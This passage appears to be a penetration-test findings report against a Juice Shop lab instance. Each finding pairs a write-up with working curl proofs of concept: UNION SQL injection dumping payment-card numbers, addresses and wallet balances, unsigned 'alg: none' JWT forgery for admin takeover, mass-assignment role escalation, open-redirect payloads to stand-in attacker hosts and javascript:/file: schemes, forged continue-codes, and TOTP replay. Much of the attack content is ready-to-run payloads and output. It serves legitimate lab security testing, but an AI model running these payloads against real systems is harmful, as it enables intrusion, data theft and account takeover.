- **From intent:** Test the never-tested order-tracking endpoint on http://172.17.0.1:3000 — probe GET /rest/track-order/{orderId} for SQL/ORM injection (fact 189 flagged it echoes arbitrary non-existent orderId values as success, a possible injection surface) and for unauthenticated order-details exposure / predictable-orderId enumeration, a distinct injection-plus-IDOR surface not covered by the /rest/products/search (finding 180) and /rest/user/login (finding 184) SQLi work or any open intent.

The public order-tracking route performs no authentication and no ownership check: a completely credential-less request (no cookie, no Authorization header) returns the full order record for an order belonging to a different account — line items with product names/quantities/prices, item and order totals, bonus/delivery prices, the delivered flag, paymentId/addressId references, the partially masked customer email and the internal order `_id`. The response also carries `Access-Control-Allow-Origin: *`, so any website can read it cross-origin.

Reproduced against three separate accounts: the order `e740-68331f75d32003ca` (created by a different test account) returns `email":"*d*r177@t*st.l*c*l"`, totalPrice 25.92, three line items, `_id":"GgsEuCmBLtdFfF8TH"`. Only mitigation present is that the customer email is vowel-masked (aeiou -> '*', e.g. `admin@juice-sh.op` -> `*dm*n@j**c*-sh.*p`); everything else is verbatim.

Amplifying weakness: order IDs are not random — they are structured as `<md5(customer email)[0:4]>-<16 random hex chars>`, verified for four accounts (admin@juice-sh.op -> 5267, a freshly registered account pfx...@t.local -> 6d4f, plus b5fa/e740 series). Since the user directory with all 26 emails is readable (fact 200), an attacker who can obtain an order ID (order-confirmation links, email/referrer leakage, shared screenshots) can derive the first 4 characters and identify the victim account from the ID alone. The remaining 16 hex chars (64 bits) appear to be random: brute-forcing md5/sha1/sha256 derivations of email+timestamp/basket/counter over ±300 s windows and counters 0..300000 produced no hits, and 25 random suffixes returned no order, so full enumeration was not achieved.

Impact: disclosure of purchase history, spend amounts, delivery/ETA and payment/address record references for any account whose order ID is known, with no authentication and cross-origin readable.

**PoC:**

```
# no credentials at all
curl -s http://172.17.0.1:3000/rest/track-order/e740-68331f75d32003ca
{"status":"success","data":[{"promotionalAmount":"0","paymentId":null,"addressId":null,"orderId":"e740-68331f75d32003ca","delivered":false,"email":"*d*r177@t*st.l*c*l","totalPrice":25.92,"products":[{"quantity":4,"id":1,"name":"Apple Juice (1000ml)","price":1.99,"total":7.96,"bonus":0},{"quantity":3,"id":2,"name":"Orange Juice (1000ml)","price":2.99,"total":8.97,"bonus":0},{"quantity":1,"id":3,"name":"Eggfruit Juice (500ml)","price":8.99,"total":8.99,"bonus":1}],"bonus":1,"deliveryPrice":0,"eta":"5","_id":"GgsEuCmBLtdFfF8TH"}]}
# response headers include: Access-Control-Allow-Origin: *

# order-ID structure (prefix = md5(email)[0:4]):
# checkout as admin@juice-sh.op  -> {"orderConfirmation":"5267-0703c519ca9b04fa"}   md5("admin@juice-sh.op")[:4] = 5267
# checkout as pfx1793372671@t.local -> {"orderConfirmation":"6d4f-986fb603cc3251d0"} md5("pfx1793372671@t.local")[:4] = 6d4f
```

### #264 — UNION SQL injection on /rest/products/search exfiltrates entire database — payment-card PANs, home addresses, wallet balances, complaints, memories (unauthenticated)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Deepen the confirmed UNION-based SQL injection at http://172.17.0.1:3000/rest/products/search (the q parameter, finding 180 which only dumped the Users table) to enumerate and exfiltrate the remaining application tables: dump sqlite_master table/column names, then extract full payment-card records (Cards: card numbers, expiry, any CVV), home addresses, complaints, wallet balances and security answers to prove exposure of payment-card data and additional PII that the Users-only dump (finding 180) and the API-level BOLA work in intent 244 do not reveal.

The unauthenticated `q` parameter of GET http://172.17.0.1:3000/rest/products/search (finding 180 / asset 2) is not limited to the Users table: the 10-column result set can be UNION-filled from ANY table, so the whole SQLite database is readable without credentials.

Discovery: `q=x')) UNION SELECT 1,2,3,4,5,6,7,8,9,10--` returns one synthetic row, proving 10 columns. sqlite_master can be enumerated with the name in column 2 and the SQL DDL in column 3 (column 3 is a text column; the raw `sql` value is dropped if placed in column 2 because the app matches only from column 2's text for the product search — placing it in col 3 works). Tables found: Addresses, BasketItems, Baskets, Captchas, Cards, ChallengeDependencies, Challenges, Complaints, Deliveries, Feedbacks, Hints, ImageCaptchas, Memories, PrivacyRequests, Products, Quantities, Recycles, SecurityAnswers, SecurityQuestions, Users, Wallets (+3 sqlite_autoindex_* and sqlite_sequence).

Schema dump highlights (all retrieved via `x')) UNION SELECT 1,replace(sql,char(10),' '),3,4,5,6,7,8,9,10 FROM sqlite_master WHERE name='<table>'--`):
- Cards: `UserId INTEGER REFERENCES Users(id), id INTEGER PRIMARY KEY AUTOINCREMENT, fullName VARCHAR(255), cardNum INTEGER, expMonth INTEGER, expYear INTEGER, createdAt, updatedAt` — there is NO CVV column (CVV is not stored; that part of the hypothesis is refuted).
- Addresses: UserId, id, fullName, mobileNum, zipCode, streetAddress, city, state, country
- Wallets: UserId, id, balance
- Complaints: UserId, id, message(4096), file
- SecurityAnswers: UserId, SecurityQuestionId, id, answer(255)
- Memories: UserId, id, caption, imagePath
- Baskets: id, coupon, UserId

Payment-card data extracted (Cards: UserId, id, fullName, cardNum, expMonth, expYear):
UserId 1 "Administrator" 4024007105648108 exp 04/2086 and 4716190207394368 exp 02/2081; UserId 2 "Jim" 5107891722278705 exp 11/2099; UserId 3 "Bender" 4716943969046208 exp 02/2081; UserId 4 "Bjoern Kimminich" 4815205605542754 exp 12/2092; UserId 17 "Tim Tester" 1234567812345678 exp 12/2099; UserId 32 "Race Card" 4242424242424242 exp 01/2099. These are other users' stored payment instruments read with no authentication and no ownership check.

Additional PII extracted:
- Addresses (6 rows, UserId/mobile): (1, Administrator, Am Lokalhorst 42, Uetersen, Schleswig-Holstein, Germany, 4917000001), (2, Jim, Dummystreet 42, Mocktown, Testilvania, United Fakedom, 4917000000), (3, 0815 Test Street, Test, Test, Test, 1234567890), (2, Room 3F 121, Deck 5, USS Enterprise, Space, 523423432), (2, Deneva Colony, Deneva, Beta Darius System, United Federation of Planets, 1000000783), (3, Robot Arms Apts 42, New New York, New New York, Planet Earth, 797675345).
- Wallets: 39 rows (UserId/balance), e.g. UserId 8 balance 13337, UserId 2 and 7 balance 100 — every customer's wallet balance exposed.
- Complaints: row id 3, UserId 1, message "I'll build my own eCommerce business! With Black Jack! And Hookers!".
- Memories: 15 rows (caption + imagePath). Feedbacks: 35 rows (comment + rating). Recycles: 9 rows. Baskets: 20 rows (UserId + coupon column). SecurityAnswers: 22 rows — note the `answer` values are stored as 64-hex SHA-256 hashes (e.g. db8b1e81c9a3e9ed03ae162f3197209977bc68c5b095c6ed4d163baa653f48a0), so plaintext security answers are NOT retrievable through SQLi (contrast the API-level exposure in fact 189).

Operational note on this deployment: the injection is length/shape-sensitive — payloads longer than roughly 95-100 characters (or with certain keywords such as the unquoted `sql` column in position 2, or column-list shapes that are not exactly 10 expressions) are rejected with the Express 500 "Error: Unexpected path: /rest/products/search?q=..." page rather than reaching SQLite, so exfiltration must be done with short, padded-column projections (e.g. one column per request: `x')) UNION SELECT id,streetAddress,3,4,5,6,7,8,9,10 FROM Addresses--`). Numeric columns (id/User/price etc.) and text columns in positions 2/3 are both usable.

Impact: complete confidentiality loss of the application database — stored payment-card PANs with expiry, customer home addresses and mobile numbers, wallet balances, complaint/memory/feedback content and password hashes — from a single unauthenticated GET, enabling payment fraud and full account takeover.

**PoC:**

```
# column count / injection point
curl -s -G 'http://172.17.0.1:3000/rest/products/search' --data-urlencode "q=x')) UNION SELECT 1,2,3,4,5,6,7,8,9,10--"
# table enumeration
curl -s -G 'http://172.17.0.1:3000/rest/products/search' --data-urlencode "q=x')) UNION SELECT 1,name,tbl_name,4,5,6,7,8,9,10 FROM sqlite_master--"
# schema of Cards (DDL in column 3)
curl -s -G 'http://172.17.0.1:3000/rest/products/search' --data-urlencode "q=x')) UNION SELECT 1,replace(sql,char(10),' '),3,4,5,6,7,8,9,10 FROM sqlite_master WHERE name='Cards'--"
# payment card PANs (UserId, id, fullName, cardNum, expMonth, expYear)
curl -s -G 'http://172.17.0.1:3000/rest/products/search' --data-urlencode "q=x')) UNION SELECT UserId,id,fullName,cardNum,expMonth,expYear,substr(createdAt,1,19),8,9,10 FROM Cards--"
# -> {"id":1,"name":1,"description":"Administrator","price":4024007105648108,"deluxePrice":4,"image":2086,...}
# home addresses (one column per request because of the ~100-char limit)
curl -s -G 'http://172.17.0.1:3000/rest/products/search' --data-urlencode "q=x')) UNION SELECT id,streetAddress,3,4,5,6,7,8,9,10 FROM Addresses--"
# wallet balances
curl -s -G 'http://172.17.0.1:3000/rest/products/search' --data-urlencode "q=x')) UNION SELECT UserId,id,balance,4,5,6,7,8,9,10 FROM Wallets--"
```

### #261 — NextGen B2B API (POST /b2b/v2/orders) accepts unsigned 'alg: none' JWTs, allowing unauthenticated access to the partner API

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test the B2B API surface documented by the Swagger UI at http://172.17.0.1:3000/api-docs/ — the NextGen B2B API whose servers prefix is /b2b/v2 and whose documented operation is POST /b2b/v2/orders — for missing/broken authentication and authorization, injection in order fields, and business-logic abuse, since this distinct API surface is not covered by any current intent.

The documented B2B API (OpenAPI doc embedded in /api-docs/swagger-ui-init.js, servers prefix /b2b/v2, operation createCustomerOrder) is protected by a bearerAuth JWT check that enforces "No Authorization header" (401), token structure (401 "Invalid token: no header in signature") and RS256 signature validity (401 "invalid signature") — but it does NOT reject tokens using the "none" algorithm. A self-crafted unsigned token with any payload ({"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"}} or even {}) is accepted and the order is processed, so an unauthenticated attacker can call the B2B API without possessing any credentials. Additionally, the route never checks that the caller is a B2B customer (the demo customer has no cid claim) and takes the customer id directly from the request body ("cid"), which it echoes back; the confirmation (orderNo/paymentDue) is fabricated from the clock and the order data is never validated or persisted, so this is an authentication/authorization bypass on the API surface rather than a data-theft primitive. Root cause overlaps the previously reported alg=none JWT acceptance (finding on account-write routes); this report records that the same bypass also exposes the B2B partner API. Signed-algorithm verification itself is intact (forged RS256 signature -> 401).

**PoC:**

```
NONE=$(python3 intent202/tok.py '{"data":{"id":1,"email":"admin@juice-sh.op","role":"admin"}}')
# NONE = base64({"typ":"JWT","alg":"none"}) + "." + base64(payload) + "."   (no signature)
curl -i -X POST http://172.17.0.1:3000/b2b/v2/orders \
  -H 'Content-Type: application/json' \
  -H "Authorization: Bearer $NONE" \
  -d '{"cid":"ATTACKER-CID","orderLines":[{"productId":1,"quantity":1}]}'
# -> HTTP/1.1 200
# -> {"cid":"ATTACKER-CID","orderNo":"aaf0777f3285323047c5996f251bbcd5","paymentDue":"2026-11-13T15:01:09.083Z"}
# Same request without the header -> 401 UnauthorizedError: No Authorization header was found
# Same with payload {} unsigned -> 200 {"cid":"EMPTYPAYLOAD",...}
# Forged RS256 signature -> 401 invalid signature (proves signed algorithms ARE verified)
```

### #254 — Unvalidated open redirect via /redirect?to= allowlist bypass (substring check) — arbitrary external host and arbitrary URI scheme

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test unvalidated redirects/forwards and HTTP header injection on http://172.17.0.1:3000 by exercising the SPA's redirect parameter (e.g. /redirect?to= an external URL) and any login/OAuth callback redirect handling, plus CRLF/response-splitting payloads in reflected parameters and the Host header — a web-mechanism class not covered by any current intent.

The Express endpoint GET /redirect?to=<url> validates the target with a substring/prefix allowlist test (allowed entries include https://github.com/juice-shop/juice-shop, http://leanpub.com/juice-shop, https://blockchain.info/address/1AbKfgvw9psQ41NbLi8kufDQTezwG8DRZm, https://explorer.dash.org/..., http://shop.spreadshirt.com/juiceshop) but then sends the caller-supplied value verbatim in the Location header. Because only "the allowlisted string appears somewhere in the value" is required, prefixing the allowed URL with any attacker host (or placing it after ? or a %23-encoded #) makes the check pass while the Location points at the attacker's domain. The same bypass allows completely arbitrary schemes (javascript:, data:, file:), i.e. a non-HTTP(s) Location header. No user interaction gating exists — the endpoint is unauthenticated, CORS-exposed (Access-Control-Allow-Origin: *) and is the destination of the SPA's own outbound/allowlist links, so a crafted /redirect?to=... link is a plausible phishing/credential-forwarding vector from the trusted origin. The allowlist also still contains deprecated third-party domains (blockchain.info, explorer.dash.org, etherscan.io, shop.spreadshirt.de) that the app operator no longer controls ("outdated allowlist").

**PoC:**

```
# 1) Redirect to attacker-controlled host (unauthenticated)
curl -i --path-as-is 'http://172.17.0.1:3000/redirect?to=https://attacker.example.net/?q=https://github.com/juice-shop/juice-shop'
HTTP/1.1 302 Found
Location: https://attacker.example.net/?q=https://github.com/juice-shop/juice-shop

# 2) Protocol-relative variant
curl -i --path-as-is 'http://172.17.0.1:3000/redirect?to=//attacker.example.net?x=https://github.com/juice-shop/juice-shop'
HTTP/1.1 302 Found
Location: //attacker.example.net?x=https://github.com/juice-shop/juice-shop

# 3) Fragment-based bypass (%23 = #, hidden from the server-side allowlist logic ordering)
curl -i --path-as-is 'http://172.17.0.1:3000/redirect?to=https://evil.example.com%23https://github.com/juice-shop/juice-shop'
HTTP/1.1 302 Found
Location: https://evil.example.com#https://github.com/juice-shop/juice-shop

# 4) Arbitrary scheme injection in Location
curl -i --path-as-is 'http://172.17.0.1:3000/redirect?to=javascript:alert(document.domain)//https://github.com/juice-shop/juice-shop'
HTTP/1.1 302 Found
Location: javascript:alert(document.domain)//https://github.com/juice-shop/juice-shop

curl -i --path-as-is 'http://172.17.0.1:3000/redirect?to=file:///etc/passwd?https://github.com/juice-shop/juice-shop'
HTTP/1.1 302 Found
Location: file:///etc/passwd?https://github.com/juice-shop/juice-shop

# 5) Plain external URL without the allowlisted substring is correctly rejected -> proves the check is only a substring match
curl -i 'http://172.17.0.1:3000/redirect?to=https://evil.example.com'
HTTP/1.1 406 Not Acceptable  ("Unrecognized target URL for redirect: https://evil.example.com")

Evidence files: intent205/probe.sh, intent205/probe2.sh, intent205/probe2.out, intent205/evidence.txt
```

### #252 — Unauthenticated, forgeable continue-code allows arbitrary write to the instance-global solved-challenge state

- **Severity:** medium
- **State:** confirmed
- **From intent:** Test the unauthenticated /rest/continue-code state-restore mechanism on http://172.17.0.1:3000 — GET /rest/continue-code returns a valid continueCode without any authentication (fact 245), and /rest/continue-code-findIt, /rest/continue-code-fixIt and POST /rest/continue-code/apply/{code} are reachable — by examining whether the code is a reversible/tamperable serialization (truncating, mutating, or substituting bytes) and whether applying a forged code restores attacker-chosen challenge/account state or triggers deserialization/error leakage, a distinct broken-access-control/sensitive-token direction not covered by any open or running intent.

GET /rest/continue-code returns a Hashids-encoded list of the challenge ids the instance considers solved (25 ids at test time). Hashids is a reversible encoding, not a signed token: the server uses the hardcoded public salt "this is my salt" with min_length 60 and alphabet "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890", and re-encoding the publicly observable solved ids from GET /api/Challenges reproduces the exact 65-character code. Because PUT /rest/continue-code/apply/{continueCode} requires no authentication, no cookie and no CSRF token, and decodes the path parameter without any integrity check or challenge-id validation, any anonymous client (or any web origin, since the response is Access-Control-Allow-Origin: *) can forge a code for an arbitrary id list and add those ids to the instance-global solved-challenge ledger. Apply is additive and irreversible (re-applying the original code does not remove ids), nonexistent ids 0/1000 are accepted with a success message, and a 59-char code is rejected while the same id padded to 60 chars is accepted, which confirms the code is not authenticated in any other way. Impact: integrity of the challenge/score state is fully attacker-controlled (e.g. every visitor's score board can be driven to arbitrary 'solved' values), and the same primitive can pre-mark challenges before they are exploited. Note: the test added challenge ids 1 and 2 to the live state (id 2 = restfulXssChallenge), which cannot be reverted through the API.

**PoC:**

```
# 1) read the public code and the public solved ids
GET /rest/continue-code            -> 200 {"continueCode":"eLhwtpUvcOCesRSOcgTMCOOhNJiJ7S1RtO1cWgcMYI9eT4ESegU4DSy7hKLUP5H5w"}
GET /api/Challenges                -> solved ids [3,4,14,...,105]

# 2) reproduce / forge codes with the shipped salt (Python)
from hashids import Hashids
H = Hashids(salt="this is my salt", min_length=60,
            alphabet="abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ1234567890")
assert H.encode(3,4,14,19,22,23,27,33,35,36,45,53,55,60,61,75,76,81,83,84,85,87,97,99,105) \
       == "eLhwtpUvcOCesRSOcgTMCOOhNJiJ7S1RtO1cWgcMYI9eT4ESegU4DSy7hKLUP5H5w"
forged = H.encode(1)          # 'NVH7uVhqtKU5cPCks4SNc2TaCllhm5i9oSQZtjacWLc68tnMiy9SV2UenHDvhY4SeQHzZ'

# 3) apply it with no credentials at all
PUT /rest/continue-code/apply/NVH7uVhqtKU5cPCks4SNc2TaCllhm5i9oSQZtjacWLc68tnMiy9SV2UenHDvhY4SeQHzZ
-> 200 {"data":"1 solved challenges have been restored."}
GET /api/Challenges -> id 1 (passwordHashLeakChallenge) "solved": true

# 4) nonexistent ids are accepted too
PUT /rest/continue-code/apply/<H.encode(1000)>  -> 200 {"data":"1 solved challenges have been restored."}
PUT /rest/continue-code/apply/<H.encode(0)>     -> 200 {"data":"1 solved challenges have been restored."}

# 5) length-only gate: 59-char code -> 404 Invalid continue code. ; 60-char code -> 200
```

### #249 — Unauthenticated Socket.IO broadcast leaks other users' challenge solution flags

- **Severity:** low
- **State:** confirmed
- **From intent:** Probe the real-time/socket.io and chatbot surface of http://172.17.0.1:3000 (/socket.io handshake and event channels) for unauthenticated connections, event injection, other-user presence/data leakage, and chatbot abuse (e.g. free coupon disclosure), a web-mechanism class distinct from the REST injection, auth, and business-logic routes already covered.

http://172.17.0.1:3000/socket.io/ accepts anonymous Engine.IO v4 connections (polling and websocket) with no token/cookie, and the default Socket.IO namespace can be joined with a bare `40` packet. On joining, the server immediately pushes the global `challenge solved` broadcast queue to the brand-new anonymous client, including each solved challenge's `key`, `name`, `challenge` text and `flag` — the exact solution token that the REST API deliberately withholds (/api/Challenges returns challenge metadata with no flag field). Any unauthenticated visitor hence receives other users' freshly solved flags, permitting challenge spoofing/flag harvesting without solving anything. The same socket accepts arbitrary client emits with no authorization check.

**PoC:**

```
WebSocket to ws://172.17.0.1:3000/socket.io/?EIO=4&transport=websocket (no cookies, no Authorization header), then send the text frame `40`; server replies `40{"sid":"..."}` followed by e.g.
42["challenge solved",{"key":"twoFactorAuthUnsafeSecretStorageChallenge","name":"Two Factor Authentication","challenge":"...","flag":"04d6e957416281fe13669a7fe685fc27cb6c53c4","hidden":false,"isRestore":false,"codingChallenge":false}]
42["challenge solved",{"key":"easterEggLevelTwoChallenge","name":"Nested Easter Egg","challenge":"...","flag":"9237a0d67e49ba39ab0d85d4caecb5808806f4bb","hidden":false,...}]
Identical leakage over polling: GET /socket.io/?EIO=4&transport=polling -> 0{"sid":...}, POST 40 -> ok, GET &sid=... -> same two `42["challenge solved",{...flag...}]` packets. Scripts: work215/ws.py, work215/sock2.py.
```

### #246 — Unauthenticated Prometheus /metrics endpoint exposes version, runtime and aggregate business data

- **Severity:** low
- **State:** confirmed
- **From intent:** Decode the base64 hint returned by the newly readable http://172.17.0.1:3000/ftp/eastere.gg (retrieved via the poison-null-byte bypass, finding 194) and follow it to any hidden path or easter-egg endpoint, then probe that path for exposed data or additional functionality — a hidden-endpoint/secret-surface direction not covered by any current intent.

GET http://172.17.0.1:3000/metrics returns HTTP 200 (text/plain; version=0.0.4) with no authentication, session or token, disclosing the application's full observability surface and derived business figures: Juice Shop and Node.js versions, startup task timings, per-category challenge-solved counts, HTTP status-code totals, and aggregates about users, orders, wallet money and social interactions. An attacker can use this to fingerprint the exact stack (Juice Shop 20.3.0 on Node v24.21.0), measure activity/liveness during exploitation (e.g. confirm whether requests reached the app via http_requests_count and 5XX counts), and leak business metrics that should never be public (total wallet balance, number of registrations including deluxe accounts, number of orders placed). No credentials were supplied for this request. Related hidden endpoints found in the same probe: /rest/continue-code discloses a continue code without auth.

PoC:
  curl -s -i http://172.17.0.1:3000/metrics | head
  HTTP/1.1 200 OK
  content-type: text/plain; version=0.0.4; charset=utf-8
(non-comment samples)
  juiceshop_version_info{version="20.3.0",major="20",minor="3",patch="0",app="juiceshop"} 1
  nodejs_version_info{version="v24.21.0",app="juiceshop"} 1
  juiceshop_users_registered_total{app="juiceshop"} 34
  juiceshop_users_registered{type="standard"} 16 / {type="deluxe"} 5
  juiceshop_wallet_balance_total{app="juiceshop"} 13891
  juiceshop_orders_placed_total{app="juiceshop"} 39
  http_requests_count{status_code="5XX"} 104 / {status_code="4XX"} 413
  juiceshop_startup_duration_seconds{task="customizeEasterEgg"} 0.002807666

Remediation: do not expose /metrics on the public listener; require authentication and source-IP allow-listing (or expose only on an internal admin port), and avoid business-value gauges in publicly reachable metrics.

**PoC:**

```
curl -s http://172.17.0.1:3000/metrics  -> HTTP 200, 27033 bytes, no auth; sample lines: juiceshop_users_registered_total 34, juiceshop_wallet_balance_total 13891, juiceshop_orders_placed_total 39, nodejs_version_info{version="v24.21.0"}, juiceshop_version_info{version="20.3.0"}
```

### #240 — Unauthenticated registration (/api/Users POST) accepts role=admin and deluxeToken -> privileged account created at signup

- **Severity:** high
- **State:** confirmed
- **From intent:** Leverage the confirmed alg=none unsigned-JWT bypass (finding 224, which works on the account-write DELETE route while signed tokens fail with DECODER routines::unsupported) to test PUT /api/Users/{id} and related account-write endpoints on http://172.17.0.1:3000 — noting finding 216 could only try this route with signed tokens — by forging an unsigned token and attempting mass-assignment of role/deluxeToken/password/profileImage on arbitrary user ids (including admin) to achieve vertical privilege escalation and full account takeover, a distinct escalation mechanism from the already-reported DELETE/erasure and data-export flaws.

The public registration endpoint POST http://172.17.0.1:3000/api/Users performs no auth and no field allow-list: any anonymous visitor can include `role` and `deluxeToken` in the JSON body and the values are persisted verbatim, producing a privileged account without any escalation step.

Observed:
- POST /api/Users {"email":"ma229adminreg@test.local","password":"Reg!229","passwordRepeat":"Reg!229","role":"admin","deluxeToken":"regdeluxe"} -> HTTP 201 {"data":{"id":38,"email":"ma229adminreg@test.local","role":"admin","deluxeToken":"regdeluxe","profileImage":"/assets/public/images/uploads/defaultAdmin.png",...}} (note the server even swapped the avatar to defaultAdmin.png based on the attacker-chosen role).
- POST /rest/user/login with those credentials -> 200; decoding the issued JWT payload gives email=ma229adminreg@test.local, role=admin, deluxeToken=regdeluxe, i.e. a fully "admin" and "deluxe"-entitled session created unauthenticated.
- Control: omitting `role` (the normal UI payload, e.g. totp219@test.local) yields role "customer", confirming the value is taken from the request body rather than forced by the server.

This is an independent privilege-escalation mechanism from the companion finding (alg=none JWT + PUT /api/Users/{id}): it needs no forged token and no existing account, and it also grants the paid "deluxe membership" entitlement for free.

**PoC:**

```
curl -s -X POST http://172.17.0.1:3000/api/Users -H 'Content-Type: application/json' \
  -d '{"email":"ma229adminreg@test.local","password":"Reg!229","passwordRepeat":"Reg!229","role":"admin","deluxeToken":"regdeluxe"}'
# -> 201 {"status":"success","data":{"id":38,"email":"ma229adminreg@test.local","role":"admin","deluxeToken":"regdeluxe",...}}
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' \
  -d '{"email":"ma229adminreg@test.local","password":"Reg!229"}'
# -> 200, JWT payload: {"id":38,...,"role":"admin","deluxeToken":"regdeluxe"}
```

### #239 — Unsigned alg=none JWT accepted by PUT /api/Users/{id} -> full admin account takeover via mass assignment (role/deluxeToken/password/profileImage)

- **Severity:** critical
- **State:** confirmed
- **From intent:** Leverage the confirmed alg=none unsigned-JWT bypass (finding 224, which works on the account-write DELETE route while signed tokens fail with DECODER routines::unsupported) to test PUT /api/Users/{id} and related account-write endpoints on http://172.17.0.1:3000 — noting finding 216 could only try this route with signed tokens — by forging an unsigned token and attempting mass-assignment of role/deluxeToken/password/profileImage on arbitrary user ids (including admin) to achieve vertical privilege escalation and full account takeover, a distinct escalation mechanism from the already-reported DELETE/erasure and data-export flaws.

The account-write handler PUT /api/Users/{id} on http://172.17.0.1:3000 (Juice Shop 20.3.0) authenticates with express-jwt configured with `algorithms:['none']`-permissive behaviour AND never validates the token subject against the URL id or any DB record, so an attacker who has no account at all can rewrite ANY user record, including admin (id 1).

Evidence chain observed in this run:
1. A genuine RS256 token issued by POST /rest/user/login is REJECTED on this route: PUT /api/Users/36 with the signed JWT -> HTTP 401 "UnauthorizedError: error:1E08010C:DECODER routines::unsupported" (the app's verification key is broken), which is why earlier intent 216 could not exercise this route with signed tokens.
2. Replacing it with a hand-forged unsigned token `{"alg":"none","typ":"JWT"}.{"data":{...},"bid":..,"iat":..}.` (empty signature) -> HTTP 200. Even a payload whose data.id is a non-existent user (9999, ghost@nowhere) is accepted, proving the principal is not validated at all.
3. The request body is merged into the user row without an allow-list: `role`, `deluxeToken`, `password`, `passwordRepeat`, `username`, `profileImage` are all persisted. Setting {"role":"admin"} on the forged token's own account returned role "admin" and auto-switched profileImage to defaultAdmin.png.
4. Cross-object takeover: with the token subject = 36, PUT /api/Users/37 {"password":"Hacked!229"} returned 200; POST /rest/user/login as ma229victim@test.local with "Hacked!229" then succeeded (200) while the victim's original password returned 401 - i.e. any account's password can be reset without knowing the old one.
5. Vertical escalation of an arbitrary account: PUT /api/Users/37 {"role":"admin","deluxeToken":"deluxe229","username":"pwned229"} persisted, and the next login's JWT payload contained role=admin and deluxeToken=deluxe229.
6. ADMIN TAKEOVER: PUT /api/Users/1 {"password":"TempPwn!229","passwordRepeat":"TempPwn!229"} -> 200; POST /rest/user/login admin@juice-sh.op/TempPwn!229 -> 200 with a JWT whose subject is id=1, email=admin@juice-sh.op, role=admin. The original password was restored afterwards (PUT password=admin123) and verified (login 200), so the box remains usable; a real attacker would simply keep the new password.
7. Without any Authorization header the same PUT returns 401, so the flaw is precisely "alg=none signature bypass + no subject/IDOR/field validation", not a missing-auth route.

Attacker impact: complete takeover of the administrative account and of every customer account (read/modify personal data, orders, wallet, role), with no credentials required. Root cause is JWT verification accepting alg=none (cryptographic failure) combined with missing authorization/ownership checks and mass assignment in the ORM update of /api/Users/{id}.

Reproduction script: work229/poc_admin_takeover.py

**PoC:**

```
NONE=$(python3 work229/forge.py '{"id":9999,"email":"ghost@nowhere","role":"customer","password":""}' 999)
# 1) takeover admin (id 1)
curl -s -X PUT http://172.17.0.1:3000/api/Users/1 -H "Authorization: Bearer $NONE" -H 'Content-Type: application/json' -d '{"password":"TempPwn!229","passwordRepeat":"TempPwn!229"}'
# -> {"status":"success","data":{"id":1,"email":"admin@juice-sh.op","role":"admin",...}}
# 2) log in as admin
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"admin@juice-sh.op","password":"TempPwn!229"}'
# -> 200 {"authentication":{"token":"eyJ0eXAiOiJKV1QiLCJSUzI1NiJ9...","bid":1,"umail":"admin@juice-sh.op"}}  (JWT data.id=1 role=admin)
# 3) same primitive on an arbitrary customer, with token subject=36:
curl -s -X PUT http://172.17.0.1:3000/api/Users/37 -H "Authorization: Bearer $NONE" -H 'Content-Type: application/json' -d '{"password":"Hacked!229","passwordRepeat":"Hacked!229","role":"admin","deluxeToken":"deluxe229"}'
curl -s -X POST http://172.17.0.1:3000/rest/user/login -H 'Content-Type: application/json' -d '{"email":"ma229victim@test.local","password":"Hacked!229"}'  # -> 200, role=admin
# control: genuine signed token is rejected on the same route (why intent 216 could not test it)
curl -s -X PUT http://172.17.0.1:3000/api/Users/36 -H "Authorization: Bearer <genuine login JWT>" -H 'Content-Type: application/json' -d '{"role":"admin"}'
# -> 401 <title>UnauthorizedError: error:1E08010C:DECODER routines::unsupported</title>
# cleanup performed: PUT /api/Users/1 {"password":"admin123","passwordRepeat":"admin123","profileImage":"assets/public/images/uploads/defaultAdmin.png"} -> login admin123 = 200
```

### #238 — TOTP second-factor is replayable and unthrottled: same tmpToken+code reused repeatedly and 25 consecutive wrong codes cause no lockout

- **Severity:** medium
- **State:** confirmed
- **From intent:** Exploit the totpSecret values leaked by GET http://172.17.0.1:3000/rest/user/authentication-details (and embedded in issued JWT payloads) to defeat two-factor authentication: enumerate which accounts have TOTP enabled, generate valid TOTP codes from the exposed secrets to complete login as 2FA-protected users (e.g. admin/wambach), and test whether the totp/totpToken step at POST /rest/user/login can be omitted, replayed, or brute-forced — a broken-authentication mechanism distinct from the password-reset, alg=none JWT-forgery, and mass-assignment routes already covered.

POST /rest/2fa/verify performs no one-time-use enforcement on either the tmpToken or the TOTP code and applies no attempt throttling. In the run, a single tmpToken obtained from POST /rest/user/login ({"status":"totp_token_required","data":{"tmpToken":...}}) and a single valid 6-digit code were submitted three separate times (immediately, after an intervening step, and after 25 failures); every submission returned HTTP 200 with a fresh full authentication JWT, so a captured code/tmpToken pair remains usable until the JWT/step expiry instead of being consumed once. Additionally, 25 consecutive wrong codes were all answered 401 with no rate limit, cooldown, or account lockout, and a correct code immediately afterwards still returned 200 — permitting online brute force of the 10^6 code space (with a ±1 step acceptance window, which further triples the hit surface: codes for counter-1, counter and counter+1 were accepted, counter±2 rejected). This matters independently of the secret leak because it allows a password-only attacker to brute-force the second factor.

**PoC:**

```
# tmpToken+code replay (same pair, three times)
curl -s -X POST http://172.17.0.1:3000/rest/2fa/verify -H 'Content-Type: application/json' \
 -d '{"tmpToken":"<tmpToken from login>","totpToken":"141400"}'   # -> HTTP 200 + JWT
curl -s -X POST http://172.17.0.1:3000/rest/2fa/verify -H 'Content-Type: application/json' \
 -d '{"tmpToken":"<same tmpToken>","totpToken":"141400"}'         # -> HTTP 200 again (replay accepted)

# no throttle: 25 wrong codes then a valid one
for i in $(seq 1 25); do ... -d '{"tmpToken":"<tmp>","totpToken":"0XXXXX"}' ; done
-> 011111:401 022222:401 ... 277775:401   (no 429/lockout)
then {"tmpToken":"<tmp>","totpToken":"141400"} -> HTTP 200

# acceptance window
offset -1 -> 200 ; offset 0 -> 200 ; offset +1 -> 200 ; offset -2/-5/-10/+2/+5/+10 -> 401
```

### #237 — Two-factor authentication bypass: forged alg=none tmpToken + TOTP secret leaked by the /rest/products/search SQLi yields full admin login as wurstbrot

- **Severity:** critical
- **State:** confirmed
